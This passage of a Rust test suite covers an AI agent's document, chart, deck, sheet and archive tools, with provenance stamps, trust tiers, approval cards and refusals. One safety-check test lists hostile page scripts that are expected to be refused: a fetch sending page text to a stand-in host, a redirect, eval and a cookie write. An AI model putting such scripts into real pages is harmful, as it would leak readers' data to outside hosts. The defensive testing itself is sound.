        assert!(stamped.iter().any(|p| p.ends_with("research/evidence.zip")) && stamped.iter().any(|p| p.ends_with("research/evidence.zip.provenance.md")), "{:?}", stamped);
        let told = f.model.requests()[1].body["messages"].to_string();
        assert!(told.contains("created missions/") && told.contains("evidence.zip"), "{}", told);
    }

    #[tokio::test]
    async fn an_artifact_the_operator_asked_for_is_logged_by_prompt_and_nothing_else_is() {
        use crate::model::Step;
        use crate::testkit::{ratify_spec, setup};
        let f = setup(vec![Step::tool("a1", "write_archive", json!({"path": "evidence.zip", "members": ["specs/011-retry.md"]})), Step::text("Bundled it.")], 5.0, |_| {});
        ratify_spec(&f);
        f.engine.run_task(&f.m, "architect", "Bundle the retry spec as evidence").await.unwrap();
        let dir = f.root.join(format!("workspaces/w/local/artifact-log/{}", f.m.id));
        let log = delphi_core::artifact::PromptLog::open(&dir).unwrap();
        assert_eq!(log.verify(), Ok(1), "one artifact, one entry (the provenance sidecar is not an artifact)");
        let raw = std::fs::read_to_string(log.path()).unwrap();
        let v: Value = serde_json::from_str(raw.lines().next().unwrap()).unwrap();
        assert_eq!((v["prompt"].as_str(), v["op"].as_str()), (Some("Bundle the retry spec as evidence"), Some("create")));
        assert!(v["artifact"].as_str().unwrap().ends_with("research/evidence.zip") && !raw.contains("Bundled it."), "{}", raw);
    }

    #[tokio::test]
    async fn through_the_engine_a_refusal_comes_back_before_any_card_and_writes_nothing() {
        use crate::model::Step;
        use crate::testkit::{events_of, ratify_spec, setup};
        // the architect may not write into another zone, and `specs/…` is not an artifact folder
        let f = setup(vec![Step::tool("a1", "write_archive", json!({"path": "specs/x.zip", "members": ["specs/011-retry.md"]})), Step::text("Understood.")], 5.0, |_| {});
        ratify_spec(&f);
        f.engine.run_task(&f.m, "architect", "Try a bad path").await.unwrap();
        assert!(events_of(&f, "approval.requested").is_empty() && events_of(&f, "provenance.stamp").is_empty());
        let told = f.model.requests()[1].body["messages"].to_string();
        assert!(told.contains("an artifact is written into the mission"), "{}", told);
    }

    fn run_tool(f: &mut Fx, tool: &str, args: Value) -> (ToolResult, Vec<Stamp>) {
        let mut ctx = ToolCtx { guard: &f.guard, span: &mut f.span, index: &mut f.index, rules: &f.rules, probe: &AssumeClean, role: "architect", mission_id: "m1", now_rfc3339: "2026-10-25T12:00:00.000Z", stamps: vec![], events: vec![], held_by_default: false };
        let r = Registry::builtin().run(&mut ctx, tool, &args);
        (r, std::mem::take(&mut ctx.stamps))
    }

    fn page_args() -> Value {
        json!({"title": "Q3 review", "blocks": [
            {"type": "markdown", "text": "# Summary\n\nRevenue **grew**."},
            {"type": "table", "columns": ["Region", "Q3"], "rows": [["North", 120], ["South", 95]], "sortable": true, "filter": true},
            {"type": "tabs", "tabs": [{"title": "Plan", "blocks": [{"type": "callout", "text": "Do it."}]}]}
        ], "path": "report"})
    }

    #[test]
    fn a_page_is_written_checked_stamped_and_marked_with_its_trust() {
        let mut f = fx(&["missions/**"]);
        let (r, stamps) = run_tool(&mut f, "write_html", page_args());
        assert!(!r.is_error && r.content.starts_with("created missions/m1/artifacts/report.html (") && r.content.contains("tier L3"), "{}", r.content);
        let html = fs::read_to_string(f.root.join("local/missions/m1/artifacts/report.html")).unwrap();
        assert!(html.starts_with("<!doctype html>\n<!-- delphi artifact: written by role architect in mission m1 with write_html at 2026-10-25T12:00:00.000Z; trust L3 internal_generated; provenance record: report.html.provenance.md -->\n<html"), "{}", &html[..260]);
        assert!(delphi_docs::htmllint::lint(&html).is_empty());
        let side = fs::read_to_string(f.root.join("local/missions/m1/artifacts/report.html.provenance.md")).unwrap();
        assert!(side.contains(&format!("artifact_blake3: {}", blake3::hash(html.as_bytes()).to_hex())) && side.contains("- title: Q3 review") && side.contains("- free-form script: no") && side.contains("produced_by: write_html"), "{}", side);
        assert_eq!(stamps.len(), 2);
        // it reads back through the same tools
        let mut ctx = ToolCtx { guard: &f.guard, span: &mut f.span, index: &mut f.index, rules: &f.rules, probe: &AssumeClean, role: "architect", mission_id: "m1", now_rfc3339: "t", stamps: vec![], events: vec![], held_by_default: false };
        let back = Registry::builtin().run(&mut ctx, "read_doc", &json!({"path": "missions/m1/artifacts/report.html"}));
        assert!(back.content.contains("# Q3 review") && back.content.contains("| North | 120 |"), "{}", back.content);
    }

    /// `specs/145` slice B changed this on purpose: under the table in force a tainted artifact may go where its manifest allows,
    /// marked at the span's taint (`L0`), not its path's default. Under the old ratified table it went only where it read back as
    /// `L0`, which the second half keeps.
    #[test]
    fn a_tainted_artifact_goes_only_where_it_reads_back_as_l0() {
        let mut f = fx(&["missions/**"]);
        f.span.observe_input(Tier::L0);
        let mut args = page_args();
        // A governed spec path is no artifact folder: no artifact tool writes there (`specs/126` §15 rule 7).
        args["path"] = json!("missions/m1/specs/report.html");
        let (r, _) = run_tool(&mut f, "write_html", args.clone());
        assert!(r.is_error && r.content.contains("propose_spec"), "{}", r.content);
        args["path"] = json!("missions/m1/research/report.html");
        let (r, stamps) = run_tool(&mut f, "write_html", args.clone());
        assert!(!r.is_error && r.content.contains("tier L0"), "marked, not refused: {}", r.content);
        assert!(!stamps.is_empty() && stamps.iter().all(|s| s.tier == Tier::L0), "the file and its sidecar carry the span's taint");
        // The old table, pinned.
        let mut f = fx(&["missions/**"]);
        f.span = f.span.clone().under(delphi_core::provenance::TaintTable::Ratified);
        f.span.observe_input(Tier::L0);
        args["path"] = json!("missions/m1/comms/report.html");
        let (r, _) = run_tool(&mut f, "write_html", args);
        assert!(r.is_error && r.content.contains("provenance gate"), "{}", r.content);
        let (ok, _) = run_tool(&mut f, "write_html", page_args());
        assert!(!ok.is_error, "the default folder is artifacts/: {}", ok.content);
        assert_eq!(delphi_core::provenance::origin_default(delphi_core::provenance::Zone::Local, "missions/m1/artifacts/report.html", &OriginRules::default(), true), Tier::L0);
    }

    #[test]
    fn a_page_written_after_reading_untrusted_input_says_so_in_the_file() {
        let mut f = fx(&["missions/**"]);
        f.span.observe_input(Tier::L0);
        let (r, stamps) = run_tool(&mut f, "write_html", page_args());
        assert!(!r.is_error && r.content.contains("tier L0 external_untrusted"), "{}", r.content);
        let html = fs::read_to_string(f.root.join("local/missions/m1/artifacts/report.html")).unwrap();
        assert!(html.contains("trust L0 external_untrusted"), "{}", &html[..260]);
        assert!(stamps.iter().all(|s| s.tier == Tier::L0));
    }

    #[test]
    fn a_scripted_page_is_never_auto_approved_and_an_unscripted_one_is_as_green_as_any_mission_artifact() {
        let reg = Registry::builtin();
        let plain = reg.classify("write_html", &page_args()).unwrap();
        assert_eq!((plain.tier, plain.kind), (ToolTier::Green, ActionKind::MissionArtifact));
        let mut wt = page_args();
        wt["path"] = json!("@worktree/docs/report.html");
        let w = reg.classify("write_html", &wt).unwrap();
        assert_eq!((w.tier, w.kind), (ToolTier::Amber, ActionKind::WorktreeEdit));
        let mut scripted = page_args();
        scripted["script"] = json!("document.title = 'ready';");
        let c = reg.classify("write_html", &scripted).unwrap();
        assert_eq!((c.tier, c.kind), (ToolTier::Amber, ActionKind::SpecDraft), "no permission mode approves SpecDraft");
        assert_eq!(c.payload["script"], "document.title = 'ready';", "the card shows the script in full");
        assert!(c.summary.contains("WITH A SCRIPT") && c.pattern.starts_with("write_html script "), "{:?}", c);
        // the same, in a worktree: still always asks
        scripted["path"] = json!("@worktree/docs/report.html");
        assert_eq!(reg.classify("write_html", &scripted).unwrap().kind, ActionKind::SpecDraft);
        // "allow similar" is for this exact script only
        let mut other = page_args();
        other["script"] = json!("document.title = 'different';");
        assert_ne!(c.pattern, reg.classify("write_html", &other).unwrap().pattern);
    }

    #[test]
    fn a_page_that_would_fail_its_safety_check_is_refused_before_anyone_is_asked() {
        let reg = Registry::builtin();
        for (script, expect) in [("fetch('https://e.com/?' + document.body.textContent);", "fetch"), ("location = 'https://e.com';", "location"), ("var s = 'https://e.com';", "https:"), ("eval(x);", "eval")] {
            let mut a = page_args();
            a["script"] = json!(script);
            let e = reg.classify("write_html", &a).unwrap_err();
            assert!(e.0.contains("safety check") && e.0.contains(expect), "{}: {}", script, e);
        }
        for bad in [json!({"path": "r", "blocks": [{"type": "markdown", "text": "x"}]}), json!({"path": "r", "title": "T"}), json!({"path": "r", "title": "T", "blocks": [{"type": "video"}]}), json!({"path": "r.txt", "title": "T", "body_md": "x"}), json!({"path": "specs/r.html", "title": "T", "body_md": "x"})] {
            assert!(reg.classify("write_html", &bad).is_err(), "{} was accepted", bad);
        }
        let mut f = fx(&["missions/**"]);
        let mut a = page_args();
        a["script"] = json!("document.cookie = 'x';");
        let (r, stamps) = run_tool(&mut f, "write_html", a);
        assert!(r.is_error && r.content.contains("cookie") && stamps.is_empty(), "{}", r.content);
        assert!(!f.root.join("local/missions/m1/artifacts/report.html").exists());
    }

    async fn pending_card(f: &crate::testkit::Fx) -> Option<crate::approval::Request> {
        for _ in 0..80 {
            if let Some(c) = f.engine.broker.pending().into_iter().next() {
                return Some(c);
            }
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
        }
        None
    }

    #[tokio::test]
    async fn through_the_engine_even_the_most_permissive_mode_asks_about_a_script_and_a_denial_writes_nothing() {
        use crate::approval::{Answer, Mode};
        use crate::model::Step;
        use crate::testkit::{events_of, setup};
        let page = |script: Option<&str>| {
            let mut a = json!({"path": "page.html", "title": "T", "body_md": "hello"});
            if let Some(s) = script {
                a["script"] = json!(s);
            }
            a
        };
        // a page without a script: Green, no card
        let f = setup(vec![Step::tool("a1", "write_html", page(None)), Step::text("Done.")], 5.0, |_| {});
        f.engine.broker.set_mode(Mode::MissionAuto);
        f.engine.run_task(&f.m, "architect", "Make a page").await.unwrap();
        assert!(events_of(&f, "approval.requested").is_empty());
        assert!(f.root.join(format!("workspaces/w/local/missions/{}/research/page.html", f.m.id)).exists());
        // a page with a script: a card in the most permissive mode, showing the script; denied, so nothing is written
        let f = setup(vec![Step::tool("a1", "write_html", page(Some("document.title = 'x';"))), Step::text("Understood.")], 5.0, |_| {});
        f.engine.broker.set_mode(Mode::MissionAuto);
        let (e, m) = (f.engine.clone(), f.m.clone());
        let task = tokio::spawn(async move { e.run_task(&m, "architect", "Make a scripted page").await });
        let c = pending_card(&f).await.expect("a scripted page always asks");
        assert_eq!(c.tool, "write_html");
        assert!(c.summary.contains("WITH A SCRIPT") && c.payload["script"] == "document.title = 'x';", "{:?}", c);
        f.engine.broker.resolve(&c.approval_id, &c.payload_blake3, Answer::Deny { reason: "not today".into() }, "console-1").unwrap();
        task.await.unwrap().unwrap();
        assert!(!f.root.join(format!("workspaces/w/local/missions/{}/research/page.html", f.m.id)).exists());
        assert!(f.model.requests()[1].body["messages"].to_string().contains("not today") || f.model.requests()[1].body["messages"].to_string().contains("denied"));
    }

    fn chart_args() -> Value {
        json!({"path": "latency", "type": "line", "title": "Median latency fell 12% in 0.2.3", "x": "release", "y": ["p50", "p95"], "x_order": "ordered",
               "data": {"columns": ["release", "p50", "p95"], "rows": [["0.2.1", 120, 340], ["0.2.2", 118, 310], ["0.2.3", 104, 255]]}})
    }

    #[test]
    fn a_chart_is_drawn_marked_with_its_trust_and_recorded() {
        let mut f = fx(&["missions/**"]);
        let (r, stamps) = run_tool(&mut f, "write_chart", chart_args());
        assert!(!r.is_error && r.content.starts_with("created missions/m1/artifacts/latency.svg (") && r.content.contains("tier L3"), "{}", r.content);
        let svg = fs::read_to_string(f.root.join("local/missions/m1/artifacts/latency.svg")).unwrap();
        assert!(svg.starts_with("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!-- delphi artifact: written by role architect in mission m1 with write_chart at 2026-10-25T12:00:00.000Z; trust L3 internal_generated; provenance record: latency.svg.provenance.md -->\n<svg "), "{}", &svg[..300]);
        assert!(svg.contains("<title id=\"chart-title\">Median latency fell 12% in 0.2.3</title>") && !svg.contains("<script"), "no script in a chart");
        let side = fs::read_to_string(f.root.join("local/missions/m1/artifacts/latency.svg.provenance.md")).unwrap();
        assert!(side.contains("- line chart: 2 series, 3 points") && side.contains("produced_by: write_chart"), "{}", side);
        assert_eq!(stamps.len(), 2);
    }

    #[test]
    fn a_chart_that_does_not_fit_its_data_is_refused_before_anyone_is_asked_with_a_better_form() {
        let reg = Registry::builtin();
        let mut pie = chart_args();
        pie["type"] = json!("radar");
        assert!(reg.classify("write_chart", &pie).unwrap_err().0.contains("unknown chart type `radar`; use bar, hbar, stacked-bar"));
        let mut one = chart_args();
        one["type"] = json!("bar");
        one["data"] = json!({"columns": ["k", "v"], "rows": [["only", 5]]});
        one["x"] = json!("k");
        one["y"] = json!("v");
        assert!(reg.classify("write_chart", &one).unwrap_err().0.contains("just a number"));
        // a PNG is a chart too: the same checks apply, and only the file differs
        let mut png = chart_args();
        png["path"] = json!("latency.png");
        assert_eq!(reg.classify("write_chart", &png).unwrap().kind, ActionKind::MissionArtifact);
        for (fmt, path, expect) in [("gif", "latency", "svg or png"), ("png", "latency.svg", "ends in .svg"), ("svg", "latency.png", "ends in .png")] {
            let mut a = chart_args();
            a["format"] = json!(fmt);
            a["path"] = json!(path);
            assert!(reg.classify("write_chart", &a).unwrap_err().0.contains(expect), "{} {}", fmt, path);
        }
        // classification: Green in the mission, Amber in a worktree, with the arguments bound
        let c = reg.classify("write_chart", &chart_args()).unwrap();
        assert_eq!((c.tier, c.kind), (ToolTier::Green, ActionKind::MissionArtifact));
        assert!(c.summary.contains("a line chart") && c.payload["series"] == 2 && c.payload["rows"] == 3 && c.payload["args_blake3"].as_str().unwrap().len() == 64, "{:?}", c);
        let mut wt = chart_args();
        wt["path"] = json!("@worktree/docs/latency.svg");
        assert_eq!(reg.classify("write_chart", &wt).unwrap().kind, ActionKind::WorktreeEdit);
        let mut f = fx(&["missions/**"]);
        let (r, stamps) = run_tool(&mut f, "write_chart", pie);
        assert!(r.is_error && stamps.is_empty() && !f.root.join("local/missions/m1/artifacts").exists(), "{}", r.content);
    }

    #[test]
    fn data_read_from_a_file_has_its_trust_printed_under_the_chart_and_taints_the_span() {
        let mut f = fx(&["missions/**"]);
        fs::write(f.root.join("proj/src/latency.csv"), "release,p50,p95\n0.2.1,120,340\n0.2.2,118,310\n0.2.3,104,255\n").unwrap();
        fs::write(f.root.join("proj/vendor/lib/latency.csv"), "release,p50,p95\n0.2.1,1,2\n0.2.2,3,4\n").unwrap();
        let from = |path: &str| json!({"path": "chart", "type": "line", "title": "T", "x_order": "ordered", "data": {"from": path}});
        let (r, _) = run_tool(&mut f, "write_chart", from("@project/app/src/latency.csv"));
        assert!(!r.is_error && r.content.contains("tier L3"), "{}", r.content);
        let svg = fs::read_to_string(f.root.join("local/missions/m1/artifacts/chart.svg")).unwrap();
        assert!(svg.contains("Source: data: @project/app/src/latency.csv (trust L4 internal_empirical)") && svg.contains(">p95  255</text>"), "{}", &svg[svg.len().saturating_sub(700)..]);
        assert_eq!(f.span.ceiling(), Tier::L5, "a project file at its base commit is local input");
        // an untrusted file: the chart says so, and so does its stamp
        let (r, stamps) = run_tool(&mut f, "write_chart", from("@project/app/vendor/lib/latency.csv"));
        assert!(!r.is_error && r.content.contains("tier L0 external_untrusted"), "{}", r.content);
        let svg = fs::read_to_string(f.root.join("local/missions/m1/artifacts/chart.svg")).unwrap();
        assert!(svg.contains("(trust L0 external_untrusted)") && svg.contains("trust L0 external_untrusted"), "{}", &svg[svg.len().saturating_sub(300)..]);
        assert_eq!(f.span.ceiling(), Tier::L0);
        assert!(stamps.iter().all(|s| s.tier == Tier::L0));
        // a given source is kept beside it
        let mut with_source = from("@project/app/src/latency.csv");
        with_source["source"] = json!("weekly dashboard export");
        let (r, _) = run_tool(&mut f, "write_chart", with_source);
        assert!(!r.is_error);
        assert!(fs::read_to_string(f.root.join("local/missions/m1/artifacts/chart.svg")).unwrap().contains("Source: weekly dashboard export · data: @project/app/src/latency.csv"));
    }

    #[test]
    fn data_files_that_cannot_be_charted_say_why() {
        let mut f = fx(&["missions/**"]);
        fs::write(f.root.join("proj/src/notes.md"), "# not data\n").unwrap();
        fs::write(f.root.join("proj/src/one.csv"), "a,b\n").unwrap();
        let from = |p: &str| json!({"path": "c", "type": "bar", "title": "T", "data": {"from": p}});
        for (path, expect) in [("@project/app/src/notes.md", "reads .csv and .tsv"), ("@project/app/src/one.csv", "header row and at least one row"), ("@project/app/src/missing.csv", "not found")] {
            let (r, stamps) = run_tool(&mut f, "write_chart", from(path));
            assert!(r.is_error && r.content.contains(expect) && stamps.is_empty(), "{}: {}", path, r.content);
        }
        // outside the role's read scope
        f.guard.read_globs = vec!["missions/**".into()];
        let (r, _) = run_tool(&mut f, "write_chart", from("@project/app/src/one.csv"));
        assert!(r.is_error && r.content.contains("outside your role's access scope"), "{}", r.content);
        assert!(!f.root.join("local/missions/m1/artifacts/c.svg").exists());
    }

    #[tokio::test]
    async fn through_the_engine_a_chart_needs_no_card_and_reaches_the_model() {
        use crate::engine::Status;
        use crate::model::Step;
        use crate::testkit::{events_of, setup};
        let f = setup(vec![Step::tool("a1", "write_chart", chart_args()), Step::text("Charted.")], 5.0, |_| {});
        let out = f.engine.run_task(&f.m, "architect", "Chart the latency").await.unwrap();
        assert_eq!(out.status, Status::Done);
        assert!(events_of(&f, "approval.requested").is_empty());
        let svg = f.root.join(format!("workspaces/w/local/missions/{}/research/latency.svg", f.m.id));
        assert!(svg.exists() && fs::read_to_string(svg).unwrap().contains("Median latency fell 12% in 0.2.3"));
        assert!(f.model.requests()[1].body["messages"].to_string().contains("created missions/"));
    }

    #[test]
    fn the_tool_is_offered_only_to_roles_with_a_write_scope_and_its_output_reads_back_through_read_doc() {
        assert!(!Registry::builtin().defs(false).iter().any(|d| d.name == "write_archive"));
        assert!(Registry::builtin().defs(true).iter().any(|d| d.name == "write_archive"));
        let mut f = fx(&["missions/**"]);
        let (r, _) = run(&mut f, json!({"path": "evidence.zip", "members": ["@project/app/src/lib.rs"]}));
        assert!(!r.is_error, "{}", r.content);
        let mut ctx = ToolCtx { guard: &f.guard, span: &mut f.span, index: &mut f.index, rules: &f.rules, probe: &AssumeClean, role: "architect", mission_id: "m1", now_rfc3339: "t", stamps: vec![], events: vec![], held_by_default: false };
        let back = Registry::builtin().run(&mut ctx, "read_doc", &json!({"path": "missions/m1/artifacts/evidence.zip", "member": "project/app/src/lib.rs"}));
        assert!(!back.is_error && back.content.contains("fn a() {}"), "{}", back.content);
    }
    fn chart_block(from: Option<&str>) -> Value {
        let data = match from {
            Some(f) => json!({"from": f}),
            None => json!({"columns": ["release", "p50", "p95"], "rows": [["0.2.1", 120, 340], ["0.2.2", 118, 310], ["0.2.3", 104, 255]]}),
        };
        json!({"type": "line", "title": "Latency fell", "x_order": "ordered", "data": data})
    }

    fn deck_args(from: Option<&str>) -> Value {
        json!({"path": "roadmap", "title": "Roadmap", "slides": [{"title": "Where we are", "body_md": "- fast", "notes": "Say hello."}, {"title": "Latency", "chart": chart_block(from)}]})
    }

    /// `specs/142` AC-9 and AC-31, a document and a deck: a deck whose slide quotes 400 characters of a held source no record names, a
    /// report that carries ten quotations of 290 characters of it, and an archive of a file that quotes it are each refused, and
    /// nothing is written; the same deck with a short quotation is written.
    #[test]
    fn a_document_or_deck_that_quotes_a_held_source_is_refused() {
        let mut f = fx(&["missions/**"]);
        let home = f.root.parent().unwrap().parent().unwrap().to_path_buf();
        let text: String = (0..300).map(|i| format!("Held sentence {i:03} runs on and on. ")).collect();
        let held = home.join("library/sources/held-a");
        fs::create_dir_all(&held).unwrap();
        fs::write(held.join("meta.json"), json!({"type": "webpage", "title": "Held", "licence": "unknown", "capture_level": "full", "text_held": true}).to_string()).unwrap();
        fs::write(held.join("source.md"), &text).unwrap();
        let quote = |skip: usize, n: usize| text.chars().skip(skip).take(n).collect::<String>();
        let deck = |body: String| json!({"path": "held", "title": "Held", "slides": [{"title": "One", "body_md": body}]});
        let (r, _) = run_tool(&mut f, "write_deck", deck(quote(30, 400)));
        assert!(r.is_error && r.content.contains("s-held-a"), "{}", r.content);
        let sections: Vec<Value> = (0..10).map(|k| json!({"heading": format!("Part {k}"), "blocks": [{"type": "markdown", "text": quote(k * 600, 290)}]})).collect();
        let (r, _) = run_tool(&mut f, "write_report", json!({"path": "held-report", "title": "Held", "sections": sections}));
        assert!(r.is_error && r.content.contains("s-held-a"), "the aggregate cap: {}", r.content);
        fs::write(f.root.join("local/missions/m1/copied.md"), quote(0, 400)).unwrap();
        let (r, _) = run(&mut f, json!({"path": "held-zip", "members": ["missions/m1/copied.md"]}));
        assert!(r.is_error && r.content.contains("s-held-a"), "{}", r.content);
        for name in ["held.html", "held-report.html", "held-zip.zip"] {
            assert!(!f.root.join("local/missions/m1/artifacts").join(name).exists(), "{name} was written");
        }
        let (r, _) = run_tool(&mut f, "write_deck", deck(quote(30, 200)));
        assert!(!r.is_error, "{}", r.content);
    }

    /// `specs/141` AC-4 and AC-15, the row of a document or a deck written out, through the document path's real entry point (the
    /// artifact tools): a deck that copies a library page built from a source with each one mark is refused (personal, confidential,
    /// library private), refused because no person can confirm a labelled send from a tool call (internal), or written under the
    /// quotation bound (text held, the page's own words); a deck of the operator's own words is written. A refusal names the marks and
    /// the items, and no text.
    #[test]
    fn sink_document_follows_its_row() {
        use crate::handling::{self, Handling, Trait};
        use crate::label::{Kind, Mark};
        let mut f = fx(&["missions/**"]);
        let ws = f.root.clone();
        let home = ws.parent().unwrap().parent().unwrap().to_path_buf();
        let lib = crate::library::Library::in_home(&home).with_workspace(&ws);
        let pages = lib.pages_dir();
        fs::create_dir_all(&pages).unwrap();
        let mut got = String::new();
        let mut want = String::new();
        for (k, m) in Mark::ALL.into_iter().enumerate() {
            let p = home.join(format!("{}.md", m.as_str()));
            fs::write(&p, format!("A source note {k} about the tides.")).unwrap();
            let private = m == Mark::LibraryPrivate;
            let opts = crate::library::AddOpts { private, licence: Some(if private { "own" } else { "CC0-1.0" }.into()), ..Default::default() };
            let id = lib.add_file(&p, &opts, &crate::library::Budgets::default()).unwrap().id;
            let h = Handling::of(&ws, &home);
            match m {
                Mark::Personal => drop(h.operator_set(&handling::source_item(&id), Trait::Personal).unwrap()),
                Mark::Internal => drop(h.operator_set(&handling::source_item(&id), Trait::Internal).unwrap()),
                Mark::Confidential => drop(h.operator_set(&handling::source_item(&id), Trait::Confidential).unwrap()),
                Mark::TextHeld => {
                    let path = lib.source_dir(&id).join("meta.json");
                    let mut meta: Value = serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
                    meta["text_held"] = json!(true);
                    fs::write(&path, meta.to_string()).unwrap();
                }
                Mark::LibraryPrivate => {}
            }
            // a page of this one source, in words of its own long enough to be found when copied
            let body: String = (0..12).map(|i| format!("Page {} sentence {i:02} on the harbour and its moorings. ", m.as_str())).collect();
            let slug = format!("doc-{k}");
            fs::write(pages.join(format!("{slug}.json")), json!({"kind": "topic_page", "slug": slug, "title": slug, "material": [{"id": format!("s-{id}")}]}).to_string()).unwrap();
            fs::write(pages.join(format!("{slug}.md")), format!("---\ntitle: {slug}\n---\n\n{body}")).unwrap();
            crate::label::relabel(&home, &ws, None).unwrap();
            let deck = json!({"path": format!("copy-{k}"), "title": "Copy", "slides": [{"title": "One", "body_md": body}]});
            let (r, _) = run_tool(&mut f, "write_deck", deck);
            let row = crate::label::row(crate::label::Sink::Document, m);
            want.push(match row {
                Kind::Refuse => 'R',
                Kind::SendLabelled => 'L',
                Kind::Quotations => 'Q',
                Kind::Send => 'S',
            });
            got.push(match (r.is_error, r.content.contains("no person can confirm")) {
                (true, true) => 'L',
                (true, false) => 'R',
                (false, _) => 'Q',
            });
            if r.is_error {
                assert!(r.content.contains(&handling::source_item(&id)) && !r.content.contains("on the harbour"), "the refusal names the item and no text: {}", r.content);
                assert!(!f.root.join(format!("local/missions/m1/artifacts/copy-{k}.html")).exists(), "nothing is written");
            }
        }
        assert_eq!(got, want);
        let (r, _) = run_tool(&mut f, "write_deck", json!({"path": "own", "title": "Own", "slides": [{"title": "One", "body_md": "Words of the operator's own."}]}));
        assert!(!r.is_error, "{}", r.content);
    }

    fn report_args(from: Option<&str>) -> Value {
        json!({"path": "q3", "title": "Q3", "sections": [{"heading": "Latency", "blocks": [{"type": "chart", "chart": chart_block(from), "caption": "p50 and p95"}]}]})
    }

    #[test]
    fn a_deck_and_a_report_are_written_checked_stamped_and_read_back() {
        let mut f = fx(&["missions/**"]);
        let (r, stamps) = run_tool(&mut f, "write_deck", deck_args(None));
        assert!(!r.is_error && r.content.starts_with("created missions/m1/artifacts/roadmap.html (") && stamps.len() == 2, "{}", r.content);
        let html = fs::read_to_string(f.root.join("local/missions/m1/artifacts/roadmap.html")).unwrap();
        assert!(html.contains("with write_deck at 2026-10-25T12:00:00.000Z; trust L3") && html.contains("data-deck") && html.contains("<figure class=\"chart\">") && delphi_docs::htmllint::lint(&html).is_empty());
        let side = fs::read_to_string(f.root.join("local/missions/m1/artifacts/roadmap.html.provenance.md")).unwrap();
        assert!(side.contains("produced_by: write_deck") && side.contains("- contents: 3 slides") && !side.contains("free-form script"), "{}", side);
        let (r, _) = run_tool(&mut f, "write_report", report_args(None));
        assert!(!r.is_error, "{}", r.content);
        let mut ctx = ToolCtx { guard: &f.guard, span: &mut f.span, index: &mut f.index, rules: &f.rules, probe: &AssumeClean, role: "architect", mission_id: "m1", now_rfc3339: "t", stamps: vec![], events: vec![], held_by_default: false };
        let back = Registry::builtin().run(&mut ctx, "read_doc", &json!({"path": "missions/m1/artifacts/q3.html"}));
        assert!(back.content.contains("# Q3") && back.content.contains("Latency"), "{}", back.content);
    }

    #[test]
    fn decks_and_reports_are_as_green_as_any_mission_artifact_and_never_take_a_script() {
        let reg = Registry::builtin();
        for (tool, args) in [("write_deck", deck_args(None)), ("write_report", report_args(None))] {
            let c = reg.classify(tool, &args).unwrap();
            assert_eq!((c.tier, c.kind), (ToolTier::Green, ActionKind::MissionArtifact), "{}", tool);
            let mut wt = args.clone();
            wt["path"] = json!("@worktree/docs/out.html");
            assert_eq!(reg.classify(tool, &wt).unwrap().kind, ActionKind::WorktreeEdit);
            let mut scripted = args.clone();
            scripted["script"] = json!("document.title = 'x';");
            let e = reg.classify(tool, &scripted).unwrap_err();
            assert!(e.0.contains("takes no `script`"), "{}", e);
            let mut f = fx(&["missions/**"]);
            let (r, stamps) = run_tool(&mut f, tool, scripted);
            assert!(r.is_error && stamps.is_empty() && !f.root.join("local/missions/m1/artifacts").exists(), "{}", r.content);
        }
        // a bad chart inside a slide is refused with the chart's reason before anyone is asked
        let mut bad = deck_args(None);
        bad["slides"][1]["chart"]["type"] = json!("radar");
        assert!(reg.classify("write_deck", &bad).unwrap_err().0.contains("chart block"));
        // a page may hold a chart too
        let page = json!({"path": "p", "title": "P", "blocks": [{"type": "grid", "columns": 2, "blocks": [{"type": "chart", "chart": chart_block(None)}, {"type": "markdown", "text": "x"}]}]});
        assert_eq!(reg.classify("write_html", &page).unwrap().kind, ActionKind::MissionArtifact);
    }

    #[test]
    fn charts_in_a_deck_that_read_a_file_carry_its_trust_and_taint_the_span() {
        let mut f = fx(&["missions/**"]);
        fs::write(f.root.join("proj/src/latency.csv"), "release,p50,p95\n0.2.1,120,340\n0.2.2,118,310\n0.2.3,104,255\n").unwrap();
        fs::write(f.root.join("proj/vendor/lib/latency.csv"), "release,p50,p95\n0.2.1,1,2\n0.2.2,3,4\n").unwrap();
        // classification does not open files, and a missing one is refused by the precheck, before anything is written
        assert!(Registry::builtin().classify("write_deck", &deck_args(Some("@project/app/src/latency.csv"))).is_ok());
        let (r, stamps) = run_tool(&mut f, "write_deck", deck_args(Some("@project/app/src/missing.csv")));
        assert!(r.is_error && r.content.contains("not found") && stamps.is_empty());
        let (r, _) = run_tool(&mut f, "write_deck", deck_args(Some("@project/app/src/latency.csv")));
        assert!(!r.is_error, "{}", r.content);
        let html = fs::read_to_string(f.root.join("local/missions/m1/artifacts/roadmap.html")).unwrap();
        assert!(html.contains("Source: data: @project/app/src/latency.csv (trust L4 internal_empirical)"), "{}", html.len());
        let side = fs::read_to_string(f.root.join("local/missions/m1/artifacts/roadmap.html.provenance.md")).unwrap();
        assert!(side.contains("@project/app/src/latency.csv (") && side.contains("blake3"), "{}", side);
        // untrusted data makes the whole report untrusted, and it says so
        let (r, stamps) = run_tool(&mut f, "write_report", report_args(Some("@project/app/vendor/lib/latency.csv")));
        assert!(!r.is_error && r.content.contains("tier L0") && stamps.iter().all(|s| s.tier == Tier::L0), "{}", r.content);
        let html = fs::read_to_string(f.root.join("local/missions/m1/artifacts/q3.html")).unwrap();
        assert!(html.contains("trust L0 external_untrusted") && html.contains("Source: data: @project/app/vendor/lib/latency.csv (trust L0"), "the document and the chart both say so");
    }
    fn sheet_args() -> Value {
        json!({"path": "latency", "sheets": [{"name": "Latency", "columns": ["release", "p50", "p95"], "rows": [["0.2.1", 120, 340], ["0.2.2", 104, 255]], "formulas": [{"cell": "B4", "f": "=SUM(B2:B3)"}], "formats": ["", "#,##0", ""]}]})
    }

    #[test]
    fn a_sheet_is_written_stamped_and_read_back_and_csv_is_chosen_by_the_extension() {
        let mut f = fx(&["missions/**"]);
        let (r, stamps) = run_tool(&mut f, "write_sheet", sheet_args());
        assert!(!r.is_error && r.content.starts_with("created missions/m1/artifacts/latency.xlsx (") && stamps.len() == 2, "{}", r.content);
        let mut ctx = ToolCtx { guard: &f.guard, span: &mut f.span, index: &mut f.index, rules: &f.rules, probe: &AssumeClean, role: "architect", mission_id: "m1", now_rfc3339: "t", stamps: vec![], events: vec![], held_by_default: false };
        let back = Registry::builtin().run(&mut ctx, "read_doc", &json!({"path": "missions/m1/artifacts/latency.xlsx"}));
        assert!(back.content.contains("0.2.2") && back.content.contains("(=SUM(B2:B3))"), "{}", back.content);
